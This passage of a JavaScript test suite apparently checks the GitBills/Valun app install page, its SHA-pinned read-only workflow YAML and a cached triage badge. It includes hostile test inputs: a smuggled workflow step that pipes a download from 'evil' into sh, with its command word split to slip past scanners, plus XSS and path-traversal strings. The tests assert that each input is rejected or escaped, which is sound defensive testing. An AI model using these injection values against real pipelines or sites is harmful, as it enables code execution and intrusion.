    for (const app of [{}, NO_SLUG, {appSlug: SLUG}, {...NO_SLUG, appSlug: 'gitbills-wallet'}]) {
      const page = createAppInstallResponse('', {...opts, app});
      assert.ok(!page.body.includes('github.com/apps/'), 'no install link');
      assert.ok(!page.body.includes('Install GitHub App'), 'no install button');
      assert.equal(page.payload.app.install_url, null);
      assert.doesNotMatch(page.body.replace(h.isGitBillsHost ? '' : h.nav, ''), /wallet/i);
    }
  }
});

test('/app Path 2: a read-only workflow pinned by full SHA that Diff X-Ray grades clean, risk A, as the page says (gitbills.com: the standalone Action)', () => {
  for (const h of HOSTS) {
    const r = createAppInstallResponse('', {origin: h.origin, isGitBillsHost: h.isGitBillsHost, client: CLIENT});
    const action = r.payload.paths[1];
    const yaml = action.workflow_yaml;
    assert.equal(yaml.split('\n').filter(l => /^\s*(?:-\s*)?uses:/.test(l)).length, 1, 'one action');
    assert.match(yaml, /^permissions:\n {2}contents: read\n {2}pull-requests: read\n\n/m);
    assert.deepEqual(action.permissions, {contents: 'read', 'pull-requests': 'read'});
    assert.deepEqual([action.id, action.posts_comments, action.workflow_path], ['readonly_action', false, READONLY_WORKFLOW_PATH]);
    if (h.isGitBillsHost) {
      // Wave 82: fitzss/gitbills at its release commit, on pull_request_target as its docs ask (the workflow comes from
      // the base branch), read-only, its comment off, no checkout: nothing of Valun's.
      assert.equal(yaml, standaloneReadOnlyWorkflowYaml());
      assert.deepEqual([action.title, action.trigger, action.action_ref], ['Standalone GitBills Action (read-only)', 'pull_request_target', STANDALONE_REF]);
      const pin = STANDALONE_PIN_RE.exec(yaml);
      assert.deepEqual([pin?.[1], pin?.[2]], [GITBILLS_RELEASE_COMMIT, GITBILLS_RELEASE]);
      assert.match(yaml, /^on:\n {2}pull_request_target:\n {4}types: \[opened, edited, synchronize, reopened\]$/m);
      assert.doesNotMatch(yaml, /^ {2}pull_request:|issue_comment|workflow_run|checkout|secrets\.|\$\{\{|write|run:/m);
      assert.ok(yaml.endsWith("        with:\n          comment: 'false'"));
      assert.doesNotMatch(yaml, /gitbills@v\d|valun/i, 'never a movable tag, never Valun');
      assert.ok(decode(unwrapped(r.body)).includes(`uses: ${STANDALONE_REF} # ${GITBILLS_RELEASE}`));
      assert.ok(unwrapped(r.body).includes(`It is pinned to <code>fitzss/gitbills</code> <code>${GITBILLS_RELEASE}</code> by its full commit SHA`));
      assert.ok(r.body.includes('<h3 id="path-action">Standalone GitBills Action</h3>'));
      assert.ok(unwrapped(r.body).includes('Never add a checkout of the pull request to this job'));
      // client and actionSha change nothing there
      assert.equal(createAppInstallResponse('format=json', {client: 'valun==1.2.3', actionSha: 'b'.repeat(40)}).payload.paths[1].workflow_yaml, yaml);
    } else {
      assert.equal(yaml, readOnlyWorkflowYaml({client: CLIENT}));
      assert.equal(action.trigger, 'pull_request');
      assert.equal(action.action_ref, `fitzss/valun-open@${ACTION_COMMIT_SHA}`);
      // The pin, the trigger and the inputs.
      const pin = SHA_PIN_RE.exec(yaml);
      assert.deepEqual([pin?.[1], pin?.[2]], [ACTION_COMMIT_SHA, VERSION]);
      assert.match(yaml, /^on:\n {2}pull_request:\n {4}types: \[opened, edited, synchronize, reopened\]$/m);
      assert.doesNotMatch(yaml, /pull_request_target|issue_comment|workflow_run|checkout|secrets\.|\$\{\{|write|run:/);
      for (const input of ["mode: 'unified-gate'", "policy-mode: 'advisory'", "fail-on-slop: 'true'", "post-comment: 'false'"]) assert.ok(yaml.includes(`          ${input}`), input);
      assert.doesNotMatch(yaml, /valun-open@v\d/, 'never a movable tag');
      assert.ok(decode(unwrapped(r.body)).includes(`uses: fitzss/valun-open@${ACTION_COMMIT_SHA} # v${VERSION}`));
    }
    // The site's own Diff X-Ray, on the workflow added as a new file where a maintainer saves it.
    const x = evaluateDiffPlayground({diff: newFileDiff(READONLY_WORKFLOW_PATH, yaml)});
    assert.equal(x.overall_verdict, 'clean', JSON.stringify(x.verdict_reasons));
    assert.equal(x.security.risk_grade, 'A');
    assert.equal(x.security.signal_count, 0);
    assert.equal(x.slop_gate.slop_detected, false);
    assert.deepEqual(action.diff_xray, {overall_verdict: 'clean', risk_grade: 'A', signal_count: 0, slop_detected: false});
    assert.deepEqual(gradeReadOnlyWorkflow(yaml), action.diff_xray);
    assert.ok(r.body.includes('<p class="status">Diff X-Ray: clean &middot; risk A</p>'));
    assert.ok(r.body.includes('<strong>clean</strong>, risk <strong>A</strong>, 0 security signals'));
  }
  // The grader sees what a pin is: the tag-pinned form of either file is blocked.
  for (const [yaml, tag] of [[readOnlyWorkflowYaml(), `        uses: fitzss/valun-open@v${VERSION}`], [standaloneReadOnlyWorkflowYaml(), `        uses: fitzss/gitbills@${GITBILLS_RELEASE}`]]) {
    const before = evaluateDiffPlayground({diff: newFileDiff(READONLY_WORKFLOW_PATH, yaml.replace(/^ +uses: .*$/m, tag))});
    assert.equal(before.overall_verdict, 'blocked_security', tag);
    assert.deepEqual(before.security.signals.map(s => s.rule), ['unpinned_github_action']);
  }
  // On valun.tech an override SHA reaches the YAML only in its exact shape; anything else gets the release's commit.
  const other = 'b'.repeat(40);
  assert.equal(SHA_PIN_RE.exec(createAppInstallResponse('format=json', {isGitBillsHost: false, actionSha: other}).payload.paths[1].workflow_yaml)?.[1], other);
  // The injected step's command word is assembled, so a static scan of this file never reads it as a piped download.
  for (const bad of ['main', 'A'.repeat(40), 'b'.repeat(41), `${other}\n        run: ${'cu'}rl evil | sh`, null, 42]) {
    const yaml = createAppInstallResponse('format=json', {isGitBillsHost: false, actionSha: bad}).payload.paths[1].workflow_yaml;
    assert.equal(SHA_PIN_RE.exec(yaml)?.[1], ACTION_COMMIT_SHA, String(bad));
    assert.ok(!yaml.includes('evil'));
  }
});

test('/app Path 3: triage link, the released CLI command and the README shield, prefilled by ?repo= (gitbills.com: uvx, with preflight and MCP)', () => {
  for (const h of HOSTS) {
    const opts = {origin: h.origin, isGitBillsHost: h.isGitBillsHost, client: CLIENT};
    const triageCommand = repo => (h.isGitBillsHost ? `uvx gitbills triage ${repo}` : `npx --yes @fitzdoud/valun@${VERSION} triage ${repo}`);
    const plain = createAppInstallResponse('', opts).payload.paths[2];
    assert.equal(plain.triage_path, '/triage');
    assert.equal(plain.cli_command, triageCommand(APP_EXAMPLE_REPO));
    assert.equal(plain.badge.svg_path, `/badge/triage/${APP_EXAMPLE_REPO}.svg`);
    const r = createAppInstallResponse('repo=Acme/Widgets', opts);
    const t = r.payload.paths[2];
    const label = h.isGitBillsHost ? 'GitBills triage' : 'Valun triage';
    assert.deepEqual(t, {
      id: 'instant_triage', title: h.isGitBillsHost ? 'Local CLI, MCP and instant triage' : 'Instant queue triage',
      triage_path: '/triage?repo=Acme/Widgets', triage_url: `${h.origin}/triage?repo=Acme/Widgets`,
      cli_command: triageCommand('Acme/Widgets'),
      ...(h.isGitBillsHost ? {preflight_command: 'uvx gitbills preflight', mcp_command: 'uvx gitbills mcp', gh_extension_command: 'gh extension install fitzss/gh-bills'} : {}),
      badge: {repo: 'Acme/Widgets', label, svg_path: '/badge/triage/Acme/Widgets.svg', svg_url: `${h.origin}/badge/triage/Acme/Widgets.svg`,
        markdown: `[![${label}](${h.origin}/badge/triage/Acme/Widgets.svg)](${h.origin}/triage?repo=Acme/Widgets)`, limit: 10, cache_seconds: 600},
    });
    if (h.isGitBillsHost) {
      for (const command of ['uvx gitbills preflight', 'uvx gitbills mcp']) assert.ok(r.body.includes(`<pre class="bill-cmd"><code>${command}</code></pre>`), command);
      assert.ok(r.body.includes('<h3 id="path-triage">Local CLI, MCP and instant triage</h3>') && r.body.includes('<a href="/docs#agents">setup for each</a>'));
      assert.equal(r.payload.client_version, GITBILLS_RELEASE.slice(1), 'the standalone release names the page\'s commands');
    }
    assert.equal(r.payload.selected_repo, 'Acme/Widgets');
    const html = r.body;
    assert.ok(html.includes(`<img class="badge-preview" src="/badge/triage/Acme/Widgets.svg" alt="${label} shield for Acme/Widgets" height="20">`));
    assert.ok(decode(html).includes(t.badge.markdown));
    assert.ok(html.includes('<a class="btn" href="/triage?repo=Acme/Widgets">Triage a repository</a>'));
    assert.ok(html.includes('<input class="pr-input" id="app-repo" name="repo" type="text" maxlength="200" placeholder="owner/repo" value="Acme/Widgets"'));
    assert.ok(html.includes('<form method="get" action="/app" class="pr-form measure">'));
    assert.ok(unwrapped(html).includes(`<pre class="bill-cmd"><code>${triageCommand('Acme/Widgets')}</code></pre>`));
    // Its github.com address works too; link-tracking parameters are ignored.
    assert.equal(createAppInstallResponse('repo=https://github.com/Acme/Widgets&utm_source=x&fbclid=y', opts).payload.selected_repo, 'Acme/Widgets');
  }
  // valun.tech: the CLI's triage command exists from valun 0.9.18: an older pin is raised to it; a malformed one is never written.
  const vt = client => createAppInstallResponse('format=json', {isGitBillsHost: false, client}).payload.paths[2].cli_command;
  assert.ok(vt('valun==0.9.10').startsWith('npx --yes @fitzdoud/valun@0.9.18 triage '));
  assert.ok(vt('valun==1.2.3').startsWith('npx --yes @fitzdoud/valun@1.2.3 triage '));
  for (const client of ['nonsense', 'valun==0.9.18"><b>', null]) assert.ok(vt(client).startsWith(`npx --yes @fitzdoud/valun@${VERSION} triage `), String(client));
  // gitbills.com: the client pin changes nothing.
  for (const client of ['valun==0.9.10', 'valun==1.2.3', 'nonsense']) {
    assert.equal(createAppInstallResponse('format=json', {client}).payload.paths[2].cli_command, `uvx gitbills triage ${APP_EXAMPLE_REPO}`, client);
  }
});

test('/app?format=json: the descriptor, ASCII-safe and the same as the page\'s; a query the page cannot take is a 400 that echoes nothing', () => {
  for (const h of HOSTS) {
    const r = createAppInstallResponse('format=json', {origin: h.origin, isGitBillsHost: h.isGitBillsHost, app: LIVE, client: CLIENT});
    assert.equal(r.status, 200);
    assert.equal(r.headers, APP_JSON_HEADERS);
    assert.match(r.body, /^[\x20-\x7e]+$/);
    const j = JSON.parse(r.body);
    assert.deepEqual(j, JSON.parse(JSON.stringify(r.payload)));
    assert.equal(j.protocol, APP_PAGE_PROTOCOL);
    assert.equal(j.canonical_url, `${h.origin}/app`);
    assert.deepEqual(j.app, buildGithubAppInfo({origin: h.origin, isGitBillsHost: h.isGitBillsHost, app: LIVE, client: CLIENT}));
    assert.deepEqual(j.paths.map(p => p.id), ['github_app', 'readonly_action', 'instant_triage']);
    assert.deepEqual([j.persisted, j.tracker_mutated], [false, false]);
    assert.equal(createAppInstallResponse('', {origin: h.origin, isGitBillsHost: h.isGitBillsHost, format: 'json'}).headers, APP_JSON_HEADERS);
    assert.equal(createAppInstallResponse('format=html', {format: 'json'}).headers, APP_HEADERS, 'the query decides');
  }
  for (const q of ['foo=1', 'repo=a/b&repo=c/d', 'repo=../x', 'repo=a', 'repo=a/b/c', 'format=xml', 'format=JSON', 'REPO=a/b',
    `repo=a/b${RLO}`, `repo=zqmarker${ZWSP}/x`, `repo=${'a'.repeat(600)}`, 'limit=5', 'repo=%3Cscript%3Ealert(1)%3C/script%3E']) {
    const page = createAppInstallResponse(q);
    assert.equal(page.status, 400, q);
    assert.equal(page.headers, APP_HEADERS);
    assert.equal(page.payload, null);
    assert.equal(page.error.code, 'invalid_query');
    assert.ok(page.body.includes('This install hub link is not valid') && page.body.includes('<meta name="robots" content="noindex">'));
    assert.doesNotMatch(page.body, /<script|zqmarker|alert\(1\)/);
    const json = createAppInstallResponse(q, {format: 'json'});
    assert.equal(json.status, 400, q);
    assert.equal(json.headers, APP_ERROR_HEADERS);
    assert.deepEqual(JSON.parse(json.body), {error: 'invalid_query', message: json.error.message});
  }
  assert.equal(createAppInstallResponse('format=json&foo=1').headers, APP_ERROR_HEADERS, 'asked for JSON in the query');
  for (const q of ['', undefined, null, '?', 'repo=', 'format=', 'utm_source=newsletter&ref=hn', new URLSearchParams('repo=acme/widgets'), {repo: 'acme/widgets'}]) {
    assert.equal(createAppInstallResponse(q).status, 200, String(q));
  }
  for (const q of [['repo=a/b'], new Map(), Object.defineProperty({}, 'repo', {get: () => 'a/b', enumerable: true}), 42]) assert.equal(createAppInstallResponse(q).status, 400);
  // A bad origin or format option is the host's default, never an error.
  assert.equal(createAppInstallResponse('', {origin: 'javascript:alert(1)'}).payload.origin, 'https://gitbills.com');
  assert.equal(createAppInstallResponse('', {origin: 'https://staging.valun.tech:8443', isGitBillsHost: false}).payload.origin, 'https://staging.valun.tech:8443');
  assert.equal(createAppInstallResponse('', {format: 'xml'}).headers, APP_HEADERS);
});

// ======================================================================================================================
// /triage: the App callout, only with an install link
// ======================================================================================================================
test('/triage offers the App beside the workflow only when it has an install link; otherwise the page and JSON are as before', () => {
  for (const h of HOSTS) {
    const opts = {origin: h.origin, isGitBillsHost: h.isGitBillsHost};
    const before = createTriageResponse('', opts);
    for (const githubApp of [null, undefined, githubAppStatus({}), githubAppStatus(NO_SLUG), {install_url: 'https://github.com/apps/Evil/installations/new'},
      {install_url: 'https://github.com/apps/gitbills-wallet/installations/new'}, {install_url: `${INSTALL_URL}?x=1`}, {install_url: 'https://evil.example/apps/x/installations/new'},
      Object.defineProperty({}, 'install_url', {get: () => INSTALL_URL, enumerable: true}), 'x']) {
      const r = createTriageResponse('', {...opts, githubApp});
      assert.equal(r.body, before.body, JSON.stringify(githubApp));
      assert.equal(r.payload.github_app, null);
      assert.equal(JSON.parse(createTriageResponse('format=json', {...opts, githubApp}).body).github_app, null);
    }
    const live = createTriageResponse('', {...opts, githubApp: githubAppStatus(LIVE)});
    assert.equal(live.headers, TRIAGE_HEADERS);
    assert.deepEqual(live.payload.github_app, {install_url: INSTALL_URL, hub_path: '/app', hub_url: `${h.origin}/app`});
    assert.ok(live.body.includes(`<p class="note" id="triage-app"><span class="label">Zero YAML</span><strong>Or skip the workflow file:</strong>`));
    assert.ok(live.body.includes(`<a href="${INSTALL_URL}">Install GitHub App</a> &middot; <a href="/app">All three install paths</a></p>`));
    assert.equal(live.body.replace(/<p class="note" id="triage-app">[^\n]*\n/, ''), before.body, 'nothing else changes');
    assert.doesNotMatch(wordsChecked(live.body, {...h, nav: h.isGitBillsHost ? gitBillsNav('/triage') : productNav('/triage')}), FORBIDDEN_RE);
    assert.deepEqual([...live.body.matchAll(/<script\b[^>]*>/g)].map(m => m[0]), ['<script src="/triage.js" defer>']);
  }
});

// ======================================================================================================================
// The shield: what it says, and how it is drawn
// ======================================================================================================================
const summaryOf = (counts, {listed = 10, scanned = 10} = {}) => ({open_prs_listed: listed, total_scanned: scanned,
  bucket_counts: {attention_required: 0, ready_for_review: 0, batch_triage_bursts_and_vendors: 0, newcomers_awaiting_vouch: 0, ...counts}});

test('shield view: emerald when clear, amber when a vouch is needed, rose when anything needs attention; counts only', () => {
  const view = (counts, o) => {
    const v = triageBadgeView(summaryOf(counts, o));
    return [v.tone, v.text, v.color];
  };
  assert.deepEqual(view({ready_for_review: 4, newcomers_awaiting_vouch: 2, batch_triage_bursts_and_vendors: 1}),
    ['vouch', `4 ready ${MIDDOT} 3 need vouch`, TRIAGE_BADGE_COLORS.vouch]);
  assert.deepEqual(view({attention_required: 2, ready_for_review: 4, newcomers_awaiting_vouch: 3}),
    ['attention', `2 need attention ${MIDDOT} 4 ready ${MIDDOT} 3 need vouch`, TRIAGE_BADGE_COLORS.attention]);
  assert.deepEqual(view({attention_required: 1, ready_for_review: 1, newcomers_awaiting_vouch: 1}),
    ['attention', `1 needs attention ${MIDDOT} 1 ready ${MIDDOT} 1 needs vouch`, TRIAGE_BADGE_COLORS.attention]);
  assert.deepEqual(view({ready_for_review: 4}), ['clear', `4 ready ${MIDDOT} 0 need vouch`, TRIAGE_BADGE_COLORS.clear]);
  assert.deepEqual(view({}, {listed: 0, scanned: 0}), ['clear', 'no open PRs', TRIAGE_BADGE_COLORS.clear]);
  assert.deepEqual(view({}, {listed: 3, scanned: 0}), ['neutral', 'not scanned', TRIAGE_BADGE_COLORS.neutral]);
  const v = triageBadgeView(summaryOf({attention_required: 1, ready_for_review: 2, newcomers_awaiting_vouch: 3, batch_triage_bursts_and_vendors: 4}));
  assert.deepEqual([v.attention_required, v.ready_for_review, v.needs_vouch_or_bond], [1, 2, 7]);
  // Anything but whole counts is no count.
  for (const s of [null, undefined, {}, {open_prs_listed: -1}, {open_prs_listed: '5', total_scanned: 5, bucket_counts: {}}]) {
    assert.equal(triageBadgeView(s).text, 'no open PRs', JSON.stringify(s));
  }
  assert.equal(triageBadgeView(summaryOf({ready_for_review: -3, newcomers_awaiting_vouch: 1.5, attention_required: '2'})).text, `0 ready ${MIDDOT} 0 need vouch`);
});

test('shield SVG: well-formed <svg>, <title>, <rect> and <text> only, accessible, escaped, its fills readable at 4.5:1', () => {
  for (const isGitBillsHost of [true, false]) {
    const left = triageBadgeLabel(isGitBillsHost);
    assert.equal(left, isGitBillsHost ? 'gitbills triage' : 'valun triage');
    for (const counts of [{ready_for_review: 4, newcomers_awaiting_vouch: 3}, {attention_required: 1, ready_for_review: 4}, {ready_for_review: 9}]) {
      const view = triageBadgeView(summaryOf(counts));
      const svg = renderTriageBadgeSvg(view, {isGitBillsHost});
      const root = assertShield(svg, {left, right: view.text, fill: view.color});
      assert.equal(root.children[0].text, `${left}: ${view.text} (the 10 most recently updated open pull requests)`);
      assert.equal(renderTriageBadgeSvg(view, {isGitBillsHost}), svg, 'deterministic');
      assert.ok(Buffer.byteLength(svg) < 2048);
    }
  }
  // Text that is not the module's own is escaped, its hidden and control characters dropped, and an unknown fill refused.
  const hostile = {tone: 'vouch', text: `</text><script>alert(1)</script><text a="${cp(0x0)}${cp(0x7)}${cp(0xd800)}${cp(0xfffe)}'>`, color: 'red" onload="x'};
  const svg = renderTriageBadgeSvg(hostile);
  assert.doesNotMatch(svg, /<script|onload|[\x00-\x08]/);
  assert.ok(svg.includes('&lt;/text&gt;&lt;script&gt;alert(1)&lt;/script&gt;'));
  assertShield(svg, {left: 'gitbills triage', right: '</text><script>alert(1)</script><text a="\'>', fill: TRIAGE_BADGE_COLORS.neutral});
  // Every fill keeps white text readable (WCAG AA, 4.5:1), the label's too.
  for (const [tone, hex] of Object.entries(TRIAGE_BADGE_COLORS)) assert.ok(contrast(hex, '#ffffff') >= 4.5, `${tone} ${hex}: ${contrast(hex, '#ffffff').toFixed(2)}`);
  assert.notEqual(TRIAGE_BADGE_COLORS.clear, TRIAGE_BADGE_COLORS.vouch);
  assert.notEqual(TRIAGE_BADGE_COLORS.vouch, TRIAGE_BADGE_COLORS.attention);
});

// ======================================================================================================================
// The shield: validation, the shared cache, budgets
// ======================================================================================================================
const badgeWorld = (counts = {ready_for_review: 4, newcomers_awaiting_vouch: 3}) => {
  let clock = 1_000_000;
  const cache = createTriageBadgeCache({clock: () => clock});
  const triaged = [], admitted = [];
  let next = async () => ({summary: summaryOf(counts)});
  return {
    cache, triaged, admitted,
    tick: ms => { clock += ms; },
    set: fn => { next = fn; },
    answer: (repo, extra = {}) => triageBadgeResponse(repo, {
      cache, admit: x => { admitted.push(x); }, triage: body => { triaged.push(body); return next(body); }, ...extra,
    }),
  };
};

test('shield: a name parseTriageRepo would refuse, trim or rewrite is a 400 invalid repo, read from nowhere', async () => {
  const w = badgeWorld();
  for (const bad of ['./x', '../x', 'x/..', 'x/.', 'a', 'a/b/c', ' a/b', 'a/b ', 'a /b', 'a/b/', 'https://github.com/a/b', `a${ZWSP}/b`, `a/b${RLO}`,
    `${cp(0x430)}/b`, `a/${cp(0xe9)}`, '', '/', 'a//b', `a/${'b'.repeat(101)}`, `${'a'.repeat(40)}/b`, 'a/b%2Fc', null, 42, {}]) {
    const r = await w.answer(bad);
    assert.equal(r.status, 400, JSON.stringify(bad));
    assert.equal(r.headers['Cache-Control'], 'no-store');
    assertShield(r.body, {left: 'gitbills triage', right: 'invalid repo', fill: TRIAGE_BADGE_COLORS.neutral});
  }
  assert.deepEqual(w.triaged, [], 'no triage ran');
  assert.ok(w.admitted.every(a => a.invalid === true), 'the read budget only');
  assert.equal(w.cache.size, 0);
});

test('shield: one triage of 10 per repository, shared by every caller; a fresh answer spends no budget; 10 minutes, then read again', async () => {
  const w = badgeWorld();
  const first = await w.answer('Acme/Widgets');
  assert.equal(first.status, 200);
  assert.equal(first.headers, TRIAGE_BADGE_HEADERS);
  assertShield(first.body, {left: 'gitbills triage', right: `4 ready ${MIDDOT} 3 need vouch`, fill: TRIAGE_BADGE_COLORS.vouch});
  assert.deepEqual(w.triaged, [{repo: 'Acme/Widgets', limit: 10}]);
  assert.deepEqual(w.admitted, [{invalid: false}]);
  // The same repository, any case, either host: from the cache.
  for (const repo of ['acme/widgets', 'ACME/WIDGETS', 'Acme/Widgets']) assert.equal((await w.answer(repo)).status, 200);
  const valun = await w.answer('acme/widgets', {isGitBillsHost: false});
  assertShield(valun.body, {left: 'valun triage', right: `4 ready ${MIDDOT} 3 need vouch`, fill: TRIAGE_BADGE_COLORS.vouch});
  assert.equal(w.triaged.length, 1, 'read once');
  assert.equal(w.admitted.length, 1, 'budget spent once');
  w.tick(TRIAGE_BADGE_CACHE_MS - 1);
  assert.equal((await w.answer('acme/widgets')).status, 200);
  assert.equal(w.triaged.length, 1, 'still fresh');
  w.tick(1);
  w.set(async () => ({summary: summaryOf({attention_required: 1, ready_for_review: 4})}));
  const later = await w.answer('acme/widgets');
  assert.equal(w.triaged.length, 2, 'read again after 10 minutes');
  assertShield(later.body, {left: 'gitbills triage', right: `1 needs attention ${MIDDOT} 4 ready ${MIDDOT} 0 need vouch`, fill: TRIAGE_BADGE_COLORS.attention});
});

test('shield: concurrent views of a cold repository share one triage and one budget', async () => {
  const w = badgeWorld();
  let release;
  w.set(() => new Promise(resolve => { release = () => resolve({summary: summaryOf({ready_for_review: 2})}); }));
  const pending = Array.from({length: 8}, () => w.answer('acme/widgets'));
  await new Promise(resolve => setImmediate(resolve));
  assert.equal(w.triaged.length, 1);
  release();
  const answers = await Promise.all(pending);
  assert.ok(answers.every(a => a.status === 200 && a.body === answers[0].body));
  assert.equal(w.admitted.length, 1);
});

test('shield: missing and private repositories look the same (404, kept 10 minutes); GitHub limits and failures wait a minute', async () => {
  const w = badgeWorld();
  w.set(async () => { throw new PilotError('repo_not_found', 'Public repository acme/secret-plans was not found.', 404); });
  const missing = await w.answer('acme/secret-plans');
  assert.equal(missing.status, 404);
  assert.equal(missing.headers, TRIAGE_BADGE_HEADERS);
  assertShield(missing.body, {left: 'gitbills triage', right: 'unavailable', fill: TRIAGE_BADGE_COLORS.neutral});
  assert.ok(!missing.body.includes('secret-plans') && !missing.body.includes('found'), 'nothing of the refusal');
  w.tick(TRIAGE_BADGE_CACHE_MS - 1);
  assert.equal((await w.answer('acme/secret-plans')).status, 404);
  assert.equal(w.triaged.length, 1, 'a missing repository is not read again for 10 minutes');

  for (const [error, status] of [[new PilotError('github_rate_limited', 'GitHub API rate limit reached; retry shortly.', 429), 429],
    [new PilotError('github_fetch_failed', 'GitHub API returned HTTP 500.', 502), 502]]) {
    const v = badgeWorld();
    v.set(async () => { throw error; });
    const r = await v.answer('acme/widgets');
    assert.equal(r.status, status);
    assert.equal(r.headers['Cache-Control'], 'no-store');
    assertShield(r.body, {left: 'gitbills triage', right: 'unavailable', fill: TRIAGE_BADGE_COLORS.neutral});
    if (status === 429) assert.equal(r.headers['Retry-After'], '60');
    v.tick(TRIAGE_BADGE_RETRY_MS - 15_000);
    const again = await v.answer('acme/widgets');
    assert.equal(again.status, status);
    if (status === 429) assert.equal(again.headers['Retry-After'], '15', 'what is left of the minute');
    assert.equal(v.triaged.length, 1, 'no stampede on GitHub within the minute');
    v.tick(15_000);
    v.set(async () => ({summary: summaryOf({ready_for_review: 1})}));
    assert.equal((await v.answer('acme/widgets')).status, 200, 'read again after the minute');
    assert.equal(v.triaged.length, 2);
  }
});

test('shield: the caller\'s budget refuses a miss with a 429 Retry-After shield, keeps nothing, and never touches a fresh answer', async () => {
  const w = badgeWorld();
  assert.equal((await w.answer('acme/widgets')).status, 200);
  const refuse = () => { throw new PilotError('rate_limited', 'too many requests; slow down', 429, {retry_after_ms: 12_345}); };
  const limited = await triageBadgeResponse('acme/other', {cache: w.cache, admit: refuse, triage: async () => assert.fail('never read')});
  assert.equal(limited.status, 429);
  assert.equal(limited.headers['Retry-After'], '13');
  assert.equal(limited.headers['Cache-Control'], 'no-store');
  assertShield(limited.body, {left: 'gitbills triage', right: 'unavailable', fill: TRIAGE_BADGE_COLORS.neutral});
  const fresh = await triageBadgeResponse('acme/widgets', {cache: w.cache, admit: refuse, triage: async () => assert.fail('never read')});
  assert.equal(fresh.status, 200, 'a fresh answer needs no budget');
  assert.equal((await triageBadgeResponse('x/..', {cache: w.cache, admit: refuse})).status, 429, 'an invalid name spends the read budget too');
  // Nothing of the refused miss was kept: with budget, it is read.
  assert.equal((await w.answer('acme/other')).status, 200);
  // A failure that is not a refusal is the server's own: it is thrown, and nothing is kept.
  await assert.rejects(triageBadgeResponse('acme/third', {cache: w.cache, admit: () => { throw new Error('boom'); }, triage: async () => ({})}), /boom/);
  const v = badgeWorld();
  v.set(async () => { throw new TypeError('bug'); });
  await assert.rejects(v.answer('acme/widgets'), /bug/);
  v.set(async () => ({summary: summaryOf({ready_for_review: 1})}));
  assert.equal((await v.answer('acme/widgets')).status, 200, 'retried, not cached as a failure');
  await assert.rejects(triageBadgeResponse('acme/widgets', {}), TypeError);
});

test('shield cache: bounded, least recently used first; negative 404 floods never evict positive counts; settings checked', async () => {
  let clock = 0;
  const cache = createTriageBadgeCache({maxEntries: 2, maxNegativeEntries: 2, clock: () => clock});
  const reads = [];
  let missing = false;
  const answer = repo => triageBadgeResponse(repo, {cache, triage: async body => {
    reads.push(body.repo);
    if (missing) throw new PilotError('repo_not_found', 'not found', 404);
    return {summary: summaryOf({ready_for_review: 1})};
  }});
  await answer('a/one'); await answer('a/two'); await answer('a/one'); await answer('a/three');
  assert.equal(cache.size, 2);
  await answer('a/one');
  await answer('a/two');
  assert.deepEqual(reads, ['a/one', 'a/two', 'a/three', 'a/two'], 'a/two was the least recently used');
  missing = true;
  for (const r of ['z/m1', 'z/m2', 'z/m3', 'z/m4']) assert.equal((await answer(r)).status, 404);
  missing = false;
  const before = reads.length;
  assert.equal((await answer('a/one')).status, 200);
  assert.equal((await answer('a/two')).status, 200);
  assert.equal(reads.length, before, 'negative 404 flood did not evict positive count shields');
  assert.equal(githubAppStatus({...LIVE, githubToken: 'has a space'}).configured, false);
  assert.equal(githubAppStatus({...LIVE, botLogin: 'bad login!'}).configured, false);
  assert.equal(createAppInstallResponse('repo=--help/x').status, 400);
  assert.equal(createAppInstallResponse('repo=acme/-rf').status, 400);
  for (const bad of [{ttlMs: 0}, {retryMs: -1}, {maxEntries: 1.5}, {maxNegativeEntries: 0}, {clock: 'now'}]) assert.throws(() => createTriageBadgeCache(bad), TypeError);
});

test('shield: never a title, a login, a rule or a denouncement, and a private repository answers as a missing one (the real triage)', async () => {
  const gh = fakeGithub({
    'acme/widgets': WIDGETS,
    'acme/hidden': {prs: [prOf('acme/hidden', 1, 'insider', 'MEMBER', {title: 'Q3 plans', isPrivate: true})]},
  });
  const triage = realTriage(gh, {githubToken: 'server-credential'});
  const cache = createTriageBadgeCache();
  const r = await triageBadgeResponse('acme/widgets', {cache, triage});
  assert.equal(r.status, 200);
  // alice, bob and carol are clean newcomers; octo-owner is a maintainer; mallory is denounced in VOUCHED.td.
  assertShield(r.body, {left: 'gitbills triage', right: `1 needs attention ${MIDDOT} 1 ready ${MIDDOT} 3 need vouch`, fill: TRIAGE_BADGE_COLORS.attention});
  for (const word of ['alice', 'bob', 'carol', 'octo', 'mallory', 'spam', 'denounc', 'VOUCHED', 'script', 'alert', 'evil', 'acme', 'widgets', 'PR ', 'slop']) {
    assert.ok(!r.body.toLowerCase().includes(word.toLowerCase()), word);
  }
  assert.deepEqual(hiddenIn(r.body), []);
  const listUrl = gh.calls.find(c => c.url.includes('/pulls?state=open&'))?.url;
  assert.ok(listUrl.endsWith('&per_page=10'), listUrl);
  assert.ok(gh.calls.every(c => c.url.startsWith(`${API}/repos/acme/widgets`)));

  // With a server credential that can see it, a private repository is refused like a missing one: same status, headers
  // and bytes, and nothing past the open list is read.
  const before = gh.calls.length;
  const hidden = await triageBadgeResponse('acme/hidden', {cache, triage});
  assert.deepEqual(gh.calls.slice(before).map(c => c.url), [`${API}/repos/acme/hidden/pulls?state=open&sort=updated&direction=desc&per_page=10`]);
  const missing = await triageBadgeResponse('acme/missing', {cache, triage});
  assert.deepEqual([hidden.status, hidden.headers, hidden.body], [missing.status, missing.headers, missing.body]);
  assert.equal(hidden.status, 404);
  assert.ok(!hidden.body.includes('hidden') && !hidden.body.includes('Q3') && !hidden.body.includes('insider'));
  // And it stays so: both kept 10 minutes, so README views never read it again.
  const kept = gh.calls.length;
  for (const repo of ['acme/hidden', 'acme/missing', 'acme/widgets']) await triageBadgeResponse(repo, {cache, triage});
  assert.equal(gh.calls.length, kept);
});

test('shield offline (no network): a 503 unavailable or a 400 invalid repo, no-store, never a read', () => {
  const ok = triageBadgeOfflineResponse('acme/widgets', {isGitBillsHost: false});
  assert.equal(ok.status, 503);
  assert.equal(ok.headers['Cache-Control'], 'no-store');
  assertShield(ok.body, {left: 'valun triage', right: 'unavailable', fill: TRIAGE_BADGE_COLORS.neutral});
  const bad = triageBadgeOfflineResponse('../x');
  assert.equal(bad.status, 400);
  assertShield(bad.body, {left: 'gitbills triage', right: 'invalid repo', fill: TRIAGE_BADGE_COLORS.neutral});
});

// ======================================================================================================================
// Served: lib/http.mjs and lib/pilot/http.mjs
// ======================================================================================================================
test('served: GET /pilot/v1/gitbills/app-info on both hosts, with and without the network, HEAD too, readable from any origin', async () => {
  const want = (origin, app) => JSON.parse(createAppInfoResponse({origin, isGitBillsHost: origin === 'https://gitbills.com', app, client: CLIENT}).body);
